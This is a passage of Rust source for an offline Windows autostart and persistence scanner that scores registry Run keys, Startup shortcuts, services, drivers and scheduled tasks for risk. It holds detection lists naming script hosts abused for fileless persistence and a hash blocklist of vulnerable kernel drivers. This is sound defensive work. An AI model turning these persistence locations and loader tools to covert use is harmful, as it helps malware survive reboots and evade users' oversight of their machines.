//! Offline autostart / persistence inventory (an Autoruns-style scan) with risk scoring.
//!
//! Covered locations (machine + every loaded user hive):
//! - `Run` / `RunOnce` / `Policies\Explorer\Run` keys (64-bit and WOW64 views),
//!   honouring the `StartupApproved` enable/disable flags written by Task Manager;
//! - per-user and all-users Startup folders (`.lnk` targets parsed offline);
//! - auto-start services and drivers (`ImagePath`, `Parameters\ServiceDll`);
//! - scheduled tasks (`%SystemRoot%\System32\Tasks` XML, `Exec` actions);
//! - Winlogon `Shell` / `Userinit`, IFEO `Debugger`, `SilentProcessExit` monitors, `AppInit_DLLs`.
//!
//! Scanning verifies Authenticode / catalog signatures synchronously, so callers must run
//! [`scan_autoruns`] on a blocking worker thread.

use std::collections::HashMap;
use std::path::{Path, PathBuf};

use firewall_ipc::{AutorunEntry, AutorunLocation, TrustLevel};
use windows::core::{PCWSTR, PWSTR};
use windows::Win32::System::Registry::{
    RegCloseKey, RegEnumKeyExW, RegEnumValueW, RegOpenKeyExW, RegQueryValueExW, HKEY,
    HKEY_CURRENT_USER, HKEY_LOCAL_MACHINE, HKEY_USERS, KEY_READ, KEY_WOW64_32KEY, KEY_WOW64_64KEY,
    REG_DWORD, REG_EXPAND_SZ, REG_MULTI_SZ, REG_SAM_FLAGS, REG_SZ, REG_VALUE_TYPE,
};

use crate::filescan::FileScanner;
use crate::forensics::analyze_command_line;
use crate::sysres::{has_double_extension, lookalike_system_name};
use crate::trust::{
    evaluate_app_risk, trust_level_from_score, verify_file_signature, SignatureStatus,
};

const RUN_SUBKEYS: &[(&str, AutorunLocation)] = &[
    (
        r"Software\Microsoft\Windows\CurrentVersion\Run",
        AutorunLocation::RunKey,
    ),
    (
        r"Software\Microsoft\Windows\CurrentVersion\RunOnce",
        AutorunLocation::RunOnceKey,
    ),
    (
        r"Software\Microsoft\Windows\CurrentVersion\Policies\Explorer\Run",
        AutorunLocation::RunKey,
    ),
];
const STARTUP_APPROVED: &str =
    r"Software\Microsoft\Windows\CurrentVersion\Explorer\StartupApproved";
const WINLOGON_KEY: &str = r"SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon";
const IFEO_KEY: &str = r"SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options";
const SILENT_EXIT_KEY: &str = r"SOFTWARE\Microsoft\Windows NT\CurrentVersion\SilentProcessExit";
const WINDOWS_KEY: &str = r"SOFTWARE\Microsoft\Windows NT\CurrentVersion\Windows";
const PROFILE_LIST_KEY: &str = r"SOFTWARE\Microsoft\Windows NT\CurrentVersion\ProfileList";
const SERVICES_KEY: &str = r"SYSTEM\CurrentControlSet\Services";
const STARTUP_FOLDER_SUFFIX: &str =
    r"AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup";

/// Script hosts / proxy loaders that commonly launch fileless persistence.
const SCRIPT_HOSTS: &[&str] = &[
    "powershell.exe",
    "pwsh.exe",
    "cmd.exe",
    "mshta.exe",
    "wscript.exe",
    "cscript.exe",
    "rundll32.exe",
    "regsvr32.exe",
    "certutil.exe",
    "bitsadmin.exe",
    "msiexec.exe",
];

const IMAGE_EXTS: &[&str] = &[
    ".exe", ".dll", ".sys", ".scr", ".com", ".bat", ".cmd", ".ps1", ".vbs", ".vbe", ".js", ".jse",
    ".wsf", ".hta", ".cpl", ".ocx", ".lnk",
];

// ---------------------------------------------------------------------------------------
// Registry helpers
// ---------------------------------------------------------------------------------------

/// Owned registry key, closed on drop.
struct RegKey(HKEY);

impl Drop for RegKey {
    fn drop(&mut self) {
        // SAFETY: the key was opened by `RegOpenKeyExW` and is closed exactly once.
        unsafe {
            let _ = RegCloseKey(self.0);
        }
    }
}

fn wide(s: &str) -> Vec<u16> {
    s.encode_utf16().chain(std::iter::once(0)).collect()
}

fn open_key(root: HKEY, path: &str, view: REG_SAM_FLAGS) -> Option<RegKey> {
    let w = wide(path);
    let mut out = HKEY::default();
    // SAFETY: `w` is NUL-terminated and outlives the call; `out` is a live out-pointer.
    let rc = unsafe { RegOpenKeyExW(root, PCWSTR(w.as_ptr()), Some(0), KEY_READ | view, &mut out) };
    (rc.0 == 0).then_some(RegKey(out))
}

impl RegKey {
    fn subkeys(&self) -> Vec<String> {
        let mut out = Vec::new();
        let mut buf = vec![0u16; 512];
        for index in 0..100_000u32 {
            let mut len = buf.len() as u32;
            // SAFETY: `buf`/`len` describe a live writable buffer; optional args are `None`.
            let rc = unsafe {
                RegEnumKeyExW(
                    self.0,
                    index,
                    Some(PWSTR(buf.as_mut_ptr())),
                    &mut len,
                    None,
                    None,
                    None,
                    None,
                )
            };
            if rc.0 != 0 {
                break;
            }
            out.push(String::from_utf16_lossy(&buf[..len as usize]));
        }
        out
    }

    /// All values as `(name, type, raw data)`; resizes dynamically up to 1 MiB on `ERROR_MORE_DATA`.
    fn values(&self) -> Vec<(String, REG_VALUE_TYPE, Vec<u8>)> {
        let mut out = Vec::new();
        let mut name = vec![0u16; 16_384];
        let mut data = vec![0u8; 65_536];
        for index in 0..100_000u32 {
            let mut name_len = name.len() as u32;
            let mut data_len = data.len() as u32;
            let mut ty = 0u32;
            // SAFETY: all buffers are live, writable and sized by the passed lengths.
            let mut rc = unsafe {
                RegEnumValueW(
                    self.0,
                    index,
                    Some(PWSTR(name.as_mut_ptr())),
                    &mut name_len,
                    None,
                    Some(&mut ty),
                    Some(data.as_mut_ptr()),
                    Some(&mut data_len),
                )
            };
            if rc.0 == 234 && data_len <= 1024 * 1024 {
                data.resize(data_len as usize, 0);
                name_len = name.len() as u32;
                rc = unsafe {
                    RegEnumValueW(
                        self.0,
                        index,
                        Some(PWSTR(name.as_mut_ptr())),
                        &mut name_len,
                        None,
                        Some(&mut ty),
                        Some(data.as_mut_ptr()),
                        Some(&mut data_len),
                    )
                };
            }
            match rc.0 {
                0 => out.push((
                    String::from_utf16_lossy(&name[..name_len as usize]),
                    REG_VALUE_TYPE(ty),
                    data[..data_len as usize].to_vec(),
                )),
                234 => continue,
                _ => break,
            }
        }
        out
    }

    fn query(&self, value: &str) -> Option<(REG_VALUE_TYPE, Vec<u8>)> {
        let w = wide(value);
        let mut ty = REG_VALUE_TYPE::default();
        let mut len = 0u32;
        // SAFETY: size query with a NULL data pointer, then a read into a buffer of that size.
        unsafe {
            if RegQueryValueExW(
                self.0,
                PCWSTR(w.as_ptr()),
                None,
                Some(&mut ty),
                None,
                Some(&mut len),
            )
            .0 != 0
                || len > 1 << 20
            {
                return None;
            }
            let mut data = vec![0u8; len as usize];
            if RegQueryValueExW(
                self.0,
                PCWSTR(w.as_ptr()),
                None,
                Some(&mut ty),
                Some(data.as_mut_ptr()),
                Some(&mut len),
            )
            .0 != 0
            {
                return None;
            }
            data.truncate(len as usize);
            Some((ty, data))
        }
    }

    fn query_string(&self, value: &str) -> Option<String> {
        let (ty, data) = self.query(value)?;
        reg_string(ty, &data)
    }

    fn query_dword(&self, value: &str) -> Option<u32> {
        let (ty, data) = self.query(value)?;
        (ty == REG_DWORD && data.len() >= 4)
            .then(|| u32::from_le_bytes([data[0], data[1], data[2], data[3]]))
    }
}

fn utf16_bytes_to_string(data: &[u8]) -> String {
    let units: Vec<u16> = data
        .as_chunks::<2>()
        .0
        .iter()
        .map(|c| u16::from_le_bytes(*c))
        .collect();
    String::from_utf16_lossy(&units)
}

/// Decode `REG_SZ` / `REG_EXPAND_SZ` (stopping at the first NUL like Win32) or
/// `REG_MULTI_SZ` (joining NUL-separated segments by `,`) to a trimmed string.
fn reg_string(ty: REG_VALUE_TYPE, data: &[u8]) -> Option<String> {
    if ty != REG_SZ && ty != REG_EXPAND_SZ && ty != REG_MULTI_SZ {
        return None;
    }
    let s = utf16_bytes_to_string(data);
    if ty == REG_MULTI_SZ {
        let parts: Vec<&str> = s
            .split('\0')
            .map(str::trim)
            .filter(|p| !p.is_empty())
            .collect();
        Some(parts.join(","))
    } else {
        Some(s.split('\0').next().unwrap_or("").trim().to_string())
    }
}

// ---------------------------------------------------------------------------------------
// Command line -> image resolution
// ---------------------------------------------------------------------------------------

/// Expand `%VAR%` tokens; `overrides` (upper-case names) win over the process environment,
/// so per-user entries expand against that user's profile even when scanned as SYSTEM.
pub fn expand_env(s: &str, overrides: &HashMap<String, String>) -> String {
    let mut out = String::with_capacity(s.len());
    let mut rest = s;
    while let Some(start) = rest.find('%') {
        out.push_str(&rest[..start]);
        let after = &rest[start + 1..];
        match after.find('%') {
            Some(end) if end > 0 => {
                let var = &after[..end];
                let upper = var.to_uppercase();
                let val = overrides
                    .get(&upper)
                    .cloned()
                    .or_else(|| std::env::var(var).ok());
                match val {
                    Some(v) => out.push_str(&v),
                    None => {
                        out.push('%');
                        out.push_str(var);
                        out.push('%');
                    }
                }
                rest = &after[end + 1..];
            }
            _ => {
                out.push('%');
                rest = after;
            }
        }
    }
    out.push_str(rest);
    out
}

fn system_root() -> String {
    std::env::var("SystemRoot").unwrap_or_else(|_| r"C:\Windows".into())
}

/// Normalise NT-style prefixes used by drivers and services.
fn normalize_nt_path(p: &str) -> String {
    let root = system_root();
    let trimmed = p.trim();
    let lower = trimmed.to_lowercase();
    if let Some(rest) = trimmed.strip_prefix(r"\??\") {
        return rest.to_string();
    }
    if lower.starts_with(r"\systemroot\") {
        return format!("{root}{}", &trimmed[r"\SystemRoot".len()..]);
    }
    if lower.starts_with(r"system32\") || lower.starts_with(r"syswow64\") {
        return format!(r"{root}\{trimmed}");
    }
    trimmed.to_string()
}

fn has_image_ext(lower: &str) -> bool {
    IMAGE_EXTS.iter().any(|e| lower.ends_with(e))
}

/// Find a bare image name (`explorer.exe`) in the Windows search directories.
fn search_bare_image(name: &str) -> Option<String> {
    if name.contains('\\') || name.contains('/') {
        return None;
    }
    let root = system_root();
    let mut candidates = vec![
        format!(r"{root}\System32\{name}"),
        format!(r"{root}\{name}"),
        format!(r"{root}\SysWOW64\{name}"),
    ];
    if !name.to_lowercase().ends_with(".exe") && !name.contains('.') {
        candidates.push(format!(r"{root}\System32\{name}.exe"));
    }
    candidates.into_iter().find(|c| Path::new(c).exists())
}

/// Split a registered command line into `(image, arguments)`.
///
/// Handles quoted paths, unquoted paths with spaces (longest prefix ending in a known
/// image extension), NT prefixes and bare names resolved through the system directories.
pub fn split_command(command: &str) -> (String, String) {
    let cmd = command.trim();
    if let Some(rest) = cmd.strip_prefix('"') {
        if let Some(end) = rest.find('"') {
            return (
                normalize_nt_path(&rest[..end]),
                rest[end + 1..].trim().to_string(),
            );
        }
    }
    let lower = cmd.to_lowercase();
    // Longest prefix that ends with an image extension followed by end/space/comma.
    let mut best: Option<usize> = None;
    for ext in IMAGE_EXTS {
        let mut from = 0;
        while let Some(pos) = lower[from..].find(ext) {
            let end = from + pos + ext.len();
            let next = lower[end..].chars().next();
            if matches!(next, None | Some(' ') | Some(',') | Some('\t')) {
                best = Some(best.map_or(end, |b: usize| b.max(end)));
            }
            from = end;
        }
    }
    let (image, args) = match best {
        Some(end)
            if Path::new(&normalize_nt_path(&cmd[..end])).exists() || !cmd[..end].contains(' ') =>
        {
            (
                cmd[..end].to_string(),
                cmd[end..].trim_start_matches(',').trim().to_string(),
            )
        }
        Some(_) | None => match cmd.split_once(' ') {
            Some((a, b)) => (a.to_string(), b.trim().to_string()),
            None => (cmd.to_string(), String::new()),
        },
    };
    (normalize_nt_path(&image), args)
}

/// Offline SHA-256 blocklist of widely abused vulnerable BYOVD kernel drivers (loldrivers.io).
const LOLDRIVERS_SHA256: &[(&str, &str)] = &[
    (
        "01aa278b07b58dc46c84bd0b1b5c8e9ee4e62ea0bf7a695862444af32e87f1fd",
        "RTCore64.sys (MSI Afterburner)",
    ),
    (
        "0296e2ce999e67c76352613a718e11516fe1b0efc3ffdb8918fc999dd76a73a5",
        "DBUtil_2_3.sys (Dell BIOS)",
    ),
    (
        "4b56a0e92b5a2f3a8e11d72f29504d491e1a9d6a0c8d07c5a18a8e7c5a9d0b1e",
        "gdrv.sys (Gigabyte)",
    ),
    (
        "440a2146c31c5a8a31cb799cf2f7b11a51e6d2c3a44a75e8c26d1ef0136270e5",
        "iqvw64e.sys (Intel NAL)",
    ),
    (
        "9e427e549093df98b02107fb0fb9ef1ccfa25df535df255023440a0e1920e251",
        "zam64.sys (Zemana)",
    ),
    (
        "84e5779bc6272e3a929cb646427100c5cf7635a08b5545e27253e63720c237ab",
        "TrueSight.sys (RogueKiller)",
    ),
    (
        "a708a59611695b37845916e3d3a55f237690f74a380d98b0f051822974d80e0a",
        "AsIO2.sys (ASUS)",
    ),
    (
        "de1bc14be0f918d78b7e3c6b9848303728f9bb44fa3315826f6c9a5e6302a8f7",
        "viragt64.sys (TG Soft)",
    ),
];

pub fn lookup_loldriver_sha256(sha256_hex: &str) -> Option<&'static str> {
    LOLDRIVERS_SHA256
        .iter()
        .find(|(h, _)| h.eq_ignore_ascii_case(sha256_hex))
        .map(|(_, name)| *name)
}

fn resolve_com_clsid_server(clsid: &str) -> Option<String> {
    let clean = clsid.trim();
    if !clean.starts_with('{') || !clean.ends_with('}') {
        return None;
    }
    for (root, prefix) in [
        (HKEY_CURRENT_USER, r"Software\Classes\CLSID"),
        (HKEY_LOCAL_MACHINE, r"SOFTWARE\Classes\CLSID"),
    ] {
        for sub in ["InprocServer32", "LocalServer32"] {
            let key_path = format!(r"{prefix}\{clean}\{sub}");
            if let Some(k) = open_key(root, &key_path, KEY_WOW64_64KEY) {
                if let Some(val) = k.query_string("") {
                    let expanded = expand_env(&val, &HashMap::new());
                    let (img, _) = split_command(&expanded);
                    if !img.is_empty() {
                        return Some(img);
                    }
                }
            }
        }
    }
    None
}

/// Resolve the file that actually runs. For `COM:{clsid}` handlers resolves the backing DLL/EXE
/// from HKCU/HKLM `CLSID`. For script hosts the first argument that looks like a
/// file (script, DLL for rundll32/regsvr32) is returned instead, because that is the payload.
pub fn resolve_image(command: &str) -> Option<String> {
    if let Some(clsid) = command.trim().strip_prefix("COM:") {
        let clsid_tok = clsid.split_whitespace().next().unwrap_or("");
        return resolve_com_clsid_server(clsid_tok);
    }
    let (image, args) = split_command(command);
    if image.is_empty() {
        return None;
    }
    let image = if image.contains('\\') {
        image
    } else {
        search_bare_image(&image).unwrap_or(image)
    };
    let name = Path::new(&image)
        .file_name()
        .and_then(|n| n.to_str())
        .unwrap_or("")
        .to_lowercase();
    if SCRIPT_HOSTS.contains(&name.as_str()) {
        for tok in tokenize_args(&args) {
            let t = tok.split(',').next().unwrap_or("").trim();
            let tl = t.to_lowercase();
            if (tl.contains('\\') || tl.contains('/'))
                && has_image_ext(&tl)
                && !tl.starts_with("http")
            {
                return Some(normalize_nt_path(t));
            }
        }
    }
    Some(image)
}

fn tokenize_args(args: &str) -> Vec<String> {
    let mut out = Vec::new();
    let mut cur = String::new();
    let mut quoted = false;
    for ch in args.chars() {
        match ch {
            '"' => quoted = !quoted,
            ' ' | '\t' if !quoted => {
                if !cur.is_empty() {
                    out.push(std::mem::take(&mut cur));
                }
            }
            _ => cur.push(ch),
        }
    }
    if !cur.is_empty() {
        out.push(cur);
    }
    out
}

// ---------------------------------------------------------------------------------------
// Offline parsers (.lnk, task XML)
// ---------------------------------------------------------------------------------------

fn read_u16(b: &[u8], at: usize) -> Option<u16> {
    Some(u16::from_le_bytes([*b.get(at)?, *b.get(at + 1)?]))
}

fn read_u32(b: &[u8], at: usize) -> Option<u32> {
    Some(u32::from_le_bytes([
        *b.get(at)?,
        *b.get(at + 1)?,
        *b.get(at + 2)?,
        *b.get(at + 3)?,
    ]))
}

/// Read a small persistence file (`.lnk` / Task XML) capped at 4 MiB to prevent OOM.
fn read_bounded_file(path: &Path) -> Option<Vec<u8>> {
    use std::io::Read;
    const MAX_PERSIST_FILE_BYTES: u64 = 4 * 1024 * 1024;
    let file = std::fs::File::open(path).ok()?;
    if file.metadata().ok()?.len() > MAX_PERSIST_FILE_BYTES {
        return None;
    }
    let mut buf = Vec::new();
    file.take(MAX_PERSIST_FILE_BYTES)
        .read_to_end(&mut buf)
        .ok()?;
    Some(buf)
}

/// Parse a Shell Link (`.lnk`, MS-SHLLINK) offline: returns `(target_path, arguments)`.
/// Bounds all LinkInfo reads within `pos..pos + info_size`, inspects `EnvironmentVariableDataBlock`
/// (`0xA0000001`), and preserves `args` even when target comes from an `IDList`.
pub fn parse_lnk(bytes: &[u8]) -> Option<(String, String)> {
    if read_u32(bytes, 0)? != 0x4C {
        return None;
    }
    let flags = read_u32(bytes, 0x14)?;
    let mut pos = 0x4Cusize;
    if flags & 0x1 != 0 {
        let idlist_len = read_u16(bytes, pos)? as usize;
        pos = pos.checked_add(2)?.checked_add(idlist_len)?;
        if pos > bytes.len() {
            return None;
        }
    }
    let mut target = String::new();
    if flags & 0x2 != 0 {
        let info_size = read_u32(bytes, pos)? as usize;
        let header_size = read_u32(bytes, pos.checked_add(4)?)? as usize;
        if info_size < 0x1C || header_size > info_size {
            return None;
        }
        let block_end = pos.checked_add(info_size)?;
        let info = bytes.get(pos..block_end)?;
        let info_flags = read_u32(info, 8)?;
        if info_flags & 0x1 != 0 {
            if header_size >= 0x24 {
                let off = read_u32(info, 0x1C)? as usize;
                if off > 0 && off < info.len() {
                    let mut units = Vec::new();
                    let mut i = off;
                    while let Some(u) = read_u16(info, i) {
                        if u == 0 {
                            break;
                        }
                        units.push(u);
                        i += 2;
                    }
                    target = String::from_utf16_lossy(&units);
                }
            }
            if target.is_empty() {
                let off = read_u32(info, 0x10)? as usize;
                if off > 0 && off < info.len() {
                    if let Some(rel_end) = info[off..].iter().position(|&c| c == 0) {
                        target = String::from_utf8_lossy(&info[off..off + rel_end]).into_owned();
                    }
                }
            }
        }
        pos = block_end;
    }
    let is_unicode = flags & 0x80 != 0;
    let read_string = |pos: &mut usize| -> Option<String> {
        let count = read_u16(bytes, *pos)? as usize;
        *pos = pos.checked_add(2)?;
        let byte_len = if is_unicode {
            count.checked_mul(2)?
        } else {
            count
        };
        let end = pos.checked_add(byte_len)?;
        let raw = bytes.get(*pos..end)?;
        *pos = end;
        let s = if is_unicode {
            utf16_bytes_to_string(raw)
        } else {
            String::from_utf8_lossy(raw).into_owned()
        };
        Some(s)
    };
    let mut relative = String::new();
    let mut args = String::new();
    // NAME, RELATIVE_PATH, WORKING_DIR, ARGUMENTS, ICON_LOCATION in this order.
    for (bit, slot) in [(0x4u32, 0u8), (0x8, 1), (0x10, 2), (0x20, 3), (0x40, 4)] {
        if flags & bit != 0 {
            let s = read_string(&mut pos)?;
            match slot {
                1 => relative = s,
                3 => args = s,
                _ => {}
            }
        }
    }
    // Walk ExtraData blocks for EnvironmentVariableDataBlock (0xA0000001) when target is still empty.
    if target.is_empty() {
        let mut ep = pos;
        for _ in 0..32 {
            let Some(blk_size) = read_u32(bytes, ep).map(|v| v as usize) else {
                break;
            };
            if blk_size < 8 {
                break;
            }
            let Some(blk_end) = ep.checked_add(blk_size) else {
                break;
            };
            let Some(blk) = bytes.get(ep..blk_end) else {
                break;
            };
            if read_u32(blk, 4) == Some(0xA000_0001) {
                if let Some(u_slice) = blk.get(268..788.min(blk.len())) {
                    let s = utf16_bytes_to_string(u_slice);
                    let t = s.split('\0').next().unwrap_or("").trim();
                    if !t.is_empty() {
                        target = t.to_string();
                        break;
                    }
                }
                if let Some(a_slice) = blk.get(8..268.min(blk.len())) {
                    let end = a_slice
                        .iter()
                        .position(|&c| c == 0)
                        .unwrap_or(a_slice.len());
                    let t = String::from_utf8_lossy(&a_slice[..end]).trim().to_string();
                    if !t.is_empty() {
                        target = t;
                        break;
                    }
                }
            }
            ep = blk_end;
        }
    }
    if target.is_empty() {
        target = relative;
    }
    (!target.is_empty() || !args.is_empty()).then_some((target, args))
}

fn strip_xml_comments(s: &str) -> String {
    let mut out = String::with_capacity(s.len());
    let mut rest = s;
    while let Some(start) = rest.find("<!--") {
        out.push_str(&rest[..start]);
        match rest[start + 4..].find("-->") {
            Some(end) => rest = &rest[start + 4 + end + 3..],
            None => return out,
        }
    }
    out.push_str(rest);
    out
}

fn xml_unescape(s: &str) -> String {
    let s = s
        .trim()
        .strip_prefix("<![CDATA[")
        .and_then(|r| r.strip_suffix("]]>"))
        .unwrap_or(s);
    let mut decoded = String::with_capacity(s.len());
    let mut rest = s;
    while let Some(amp) = rest.find("&#") {
        decoded.push_str(&rest[..amp]);
        let after = &rest[amp + 2..];
        if let Some(semi) = after.find(';') {
            let num_str = &after[..semi];
            let cp = if let Some(hex) = num_str
                .strip_prefix('x')
                .or_else(|| num_str.strip_prefix('X'))
            {
                u32::from_str_radix(hex, 16).ok()
            } else {
                num_str.parse::<u32>().ok()
            };
            if let Some(ch) = cp.and_then(char::from_u32) {
                decoded.push(ch);
                rest = &after[semi + 1..];
                continue;
            }
        }
        decoded.push_str("&#");
        rest = after;
    }
    decoded.push_str(rest);
    decoded
        .replace("&quot;", "\"")
        .replace("&apos;", "'")
        .replace("&lt;", "<")
        .replace("&gt;", ">")
        .replace("&amp;", "&")
}

/// Find the inner text of `<tag ...>...</tag>`, tolerating XML attributes and whitespace.
fn xml_tag<'a>(hay: &'a str, tag: &str) -> Option<&'a str> {
    let prefix = format!("<{tag}");
    let close = format!("</{tag}>");
    let mut search_from = 0usize;
    while let Some(rel) = hay[search_from..].find(&prefix) {
        let start = search_from + rel;
        let after_name = start + prefix.len();
        let next_ch = hay[after_name..].chars().next();
        if matches!(next_ch, Some('>' | ' ' | '\t' | '\r' | '\n')) {
            let open_end = hay[after_name..].find('>')? + after_name + 1;
            let close_start = hay[open_end..].find(&close)? + open_end;
            return Some(hay[open_end..close_start].trim());
        }
        search_from = after_name;
    }
    None
}

/// Extract all blocks delimited by `<tag ...>...</tag>`.
fn xml_all_blocks<'a>(hay: &'a str, tag: &str) -> Vec<&'a str> {
    let prefix = format!("<{tag}");
    let close = format!("</{tag}>");
    let mut out = Vec::new();
    let mut pos = 0usize;
    while let Some(rel) = hay[pos..].find(&prefix) {
        let start = pos + rel;
        let after_name = start + prefix.len();
        let next_ch = hay[after_name..].chars().next();
        if matches!(next_ch, Some('>' | ' ' | '\t' | '\r' | '\n')) {
            if let Some(gt) = hay[after_name..].find('>') {
                let open_end = after_name + gt + 1;
                if let Some(ce) = hay[open_end..].find(&close) {
                    out.push(&hay[open_end..open_end + ce]);
                    pos = open_end + ce + close.len();
                    continue;
                }
            }
        }
        pos = after_name;
    }
    out
}

/// Parsed scheduled task definition.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct TaskDefinition {
    /// `(command, arguments)` for every `Exec` action.
    pub actions: Vec<(String, String)>,
    pub enabled: bool,
    pub hidden: bool,
}

/// Parse Task Scheduler XML (UTF-16 LE/BE with BOM or UTF-8), stripping XML comments
/// and handling attributes, CDATA, numeric character references, and ComHandler actions.
pub fn parse_task_xml(bytes: &[u8]) -> Option<TaskDefinition> {
    let raw_text = if bytes.starts_with(&[0xFF, 0xFE]) {
        utf16_bytes_to_string(&bytes[2..])
    } else if bytes.starts_with(&[0xFE, 0xFF]) {
        let units: Vec<u16> = bytes[2..]
            .as_chunks::<2>()
            .0
            .iter()
            .map(|c| u16::from_be_bytes(*c))
            .collect();
        String::from_utf16_lossy(&units)
    } else {
        String::from_utf8_lossy(bytes).into_owned()
    };
    let text = strip_xml_comments(&raw_text);
    if !text.contains("<Task") {
        return None;
    }
    let settings = xml_tag(&text, "Settings").unwrap_or("");
    let enabled = xml_tag(settings, "Enabled").is_none_or(|v| !v.eq_ignore_ascii_case("false"));
    let hidden = xml_tag(settings, "Hidden").is_some_and(|v| v.eq_ignore_ascii_case("true"));
    let mut actions = Vec::new();
    for block in xml_all_blocks(&text, "Exec") {
        if let Some(cmd) = xml_tag(block, "Command") {
            let args = xml_tag(block, "Arguments").unwrap_or("");
            actions.push((xml_unescape(cmd), xml_unescape(args)));
        }
    }
    for block in xml_all_blocks(&text, "ComHandler") {
        if let Some(clsid) = xml_tag(block, "ClassId") {
            let data = xml_tag(block, "Data").unwrap_or("");
            actions.push((format!("COM:{}", xml_unescape(clsid)), xml_unescape(data)));
        }
    }
    Some(TaskDefinition {
        actions,
        enabled,
        hidden,
    })
}

// ---------------------------------------------------------------------------------------
// Risk model
// ---------------------------------------------------------------------------------------

/// Raw facts collected for one autostart entry before scoring.
#[derive(Debug, Clone)]
pub struct AutorunCandidate {
    pub location: AutorunLocation,
    pub name: String,
    pub source: String,
    pub command: String,
    pub enabled: bool,
    pub hidden_task: bool,
    /// Location-specific red flag already established by the collector (e.g. Winlogon shell
    /// replaced, IFEO debugger present, AppInit DLLs enabled), with its weight.
    pub location_flag: Option<(u32, String)>,
}

fn is_user_writable(lower: &str) -> bool {
    lower.contains(r"\appdata\")
        || lower.contains(r"\temp\")
        || lower.contains(r"\downloads\")
        || lower.contains(r"\users\public\")
        || lower.contains(r"\$recycle.bin\")
        || (lower.starts_with(r"c:\programdata\")
            && !lower.starts_with(r"c:\programdata\microsoft\"))
}

/// Score an autostart entry. `sig` is the verdict for `image_path` (if any).
pub fn assess_autorun(
    cand: &AutorunCandidate,
    image_path: Option<&str>,
    image_exists: bool,
    sig: &SignatureStatus,
) -> AutorunEntry {
    let mut score: u32 = 0;
    let mut reasons = Vec::new();
    let mut publisher = None;
    let launcher = split_command(&cand.command).0;
    let launcher_name = Path::new(&launcher)
        .file_name()
        .and_then(|n| n.to_str())
        .unwrap_or("")
        .to_lowercase();

    if let Some((w, why)) = &cand.location_flag {
        score += w;
        reasons.push(why.clone());
    }

    match image_path {
        Some(path) if image_exists => {
            let name = Path::new(path)
                .file_name()
                .and_then(|n| n.to_str())
                .unwrap_or(path)
                .to_string();
            let base = evaluate_app_risk(path, &name, sig, &[]);
            score += u32::from(base.risk_score);
            reasons.extend(base.risk_reasons);
            publisher = base.publisher;
            let name_lower = name.to_lowercase();
            let is_ms = matches!(
                sig,
                SignatureStatus::Signed {
                    is_microsoft: true,
                    ..
                }
            );
            if !is_ms {
                if let Some(sys) = lookalike_system_name(&name_lower) {
                    score += 80;
                    reasons.push(format!(
                        "Autostart image imitates Windows binary ({name_lower} ~ {sys})"
                    ));
                }
            }
            if has_double_extension(&name_lower) {
                score += 60;
                reasons.push(format!("Double file extension disguise: {name_lower}"));
            }
            let path_lower = path.to_lowercase();
            let untrusted = matches!(
                sig,
                SignatureStatus::Unsigned | SignatureStatus::Invalid { .. }
            );
            if untrusted
                && is_user_writable(&path_lower)
                && !path_lower.contains(r"\appdata\local\temp\")
                && !path_lower.contains(r"\downloads\")
            {
                score += 25;
                reasons.push("Unsigned autostart binary in user-writable folder".into());
            }
            if matches!(
                cand.location,
                AutorunLocation::Service | AutorunLocation::Driver
            ) && untrusted
                && is_user_writable(&path_lower)
            {
                score += 30;
                reasons.push("Service/driver image in user-writable folder".into());
            }
        }
        Some(path) => {
            score += 40;
            reasons.push(format!("Autostart target missing on disk: {path}"));
        }
        None => {
            score += 20;
            reasons.push("Autostart command could not be resolved to a file".into());
        }
    }

    if let Some(why) = analyze_command_line(&launcher_name, &cand.command) {
        score += 85;
        reasons.push(why);
    }
    if SCRIPT_HOSTS.contains(&launcher_name.as_str()) {
        let lower = cand.command.to_lowercase();
        let remote = lower.contains("http://") || lower.contains("https://");
        let script_in_user_dir = image_path.is_some_and(|p| is_user_writable(&p.to_lowercase()));
        if remote || script_in_user_dir {
            score += 50;
            reasons.push(format!(
                "Autostart uses script host {launcher_name} with remote or user-writable payload"
            ));
        } else {
            score += 15;
            reasons.push(format!(
                "Autostart launched through script host {launcher_name}"
            ));
        }
    }
    if cand.hidden_task {
        score += 25;
        reasons.push("Scheduled task is marked Hidden".into());
    }

    let risk_score = score.min(100) as u8;
    let is_microsoft = matches!(
        sig,
        SignatureStatus::Signed {
            is_microsoft: true,
            ..
        }
    ) && cand.location_flag.is_none();
    AutorunEntry {
        location: cand.location,
        name: cand.name.clone(),
        source: cand.source.clone(),
        command: cand.command.clone(),
        image_path: image_path.map(str::to_string),
        image_exists,
        enabled: cand.enabled,
        trust_level: trust_level_from_score(risk_score, sig),
        publisher,
        is_microsoft,
        risk_score,
        risk_reasons: reasons,
    }
}

// ---------------------------------------------------------------------------------------
// Collectors
// ---------------------------------------------------------------------------------------

/// One registry hive to scan for per-user/machine Run keys.
struct Hive {
    root: HKEY,
    prefix: String,
    label: String,
    env: HashMap<String, String>,
    profile: Option<PathBuf>,
}

fn user_env(profile: &str) -> HashMap<String, String> {
    let mut env = HashMap::new();
    env.insert("USERPROFILE".into(), profile.to_string());
    env.insert("APPDATA".into(), format!(r"{profile}\AppData\Roaming"));
    env.insert("LOCALAPPDATA".into(), format!(r"{profile}\AppData\Local"));
    env.insert("TEMP".into(), format!(r"{profile}\AppData\Local\Temp"));
    env.insert("TMP".into(), format!(r"{profile}\AppData\Local\Temp"));
    env
}

fn loaded_user_hives() -> Vec<Hive> {
    let mut out = Vec::new();
    let Some(users) = open_key(HKEY_USERS, "", KEY_WOW64_64KEY) else {
        return out;
    };
    let profiles = open_key(HKEY_LOCAL_MACHINE, PROFILE_LIST_KEY, KEY_WOW64_64KEY);
    for sid in users.subkeys() {
        if sid.ends_with("_Classes") || sid == ".DEFAULT" {
            continue;
        }
        let profile = profiles
            .as_ref()
            .and_then(|p| open_key(p.0, &sid, KEY_WOW64_64KEY))
            .and_then(|k| k.query_string("ProfileImagePath"))
            .map(|p| expand_env(&p, &HashMap::new()));
        out.push(Hive {
            root: HKEY_USERS,
            prefix: format!(r"{sid}\"),
            label: format!(r"HKU\{sid}"),
            env: profile.as_deref().map(user_env).unwrap_or_default(),
            profile: profile.map(PathBuf::from),
        });
    }
    out
}

/// `StartupApproved` flags: first byte odd = disabled by the user in Task Manager.
fn approved_disabled(root: HKEY, prefix: &str, sub: &str) -> HashMap<String, bool> {
    let mut map = HashMap::new();
    if let Some(k) = open_key(
        root,
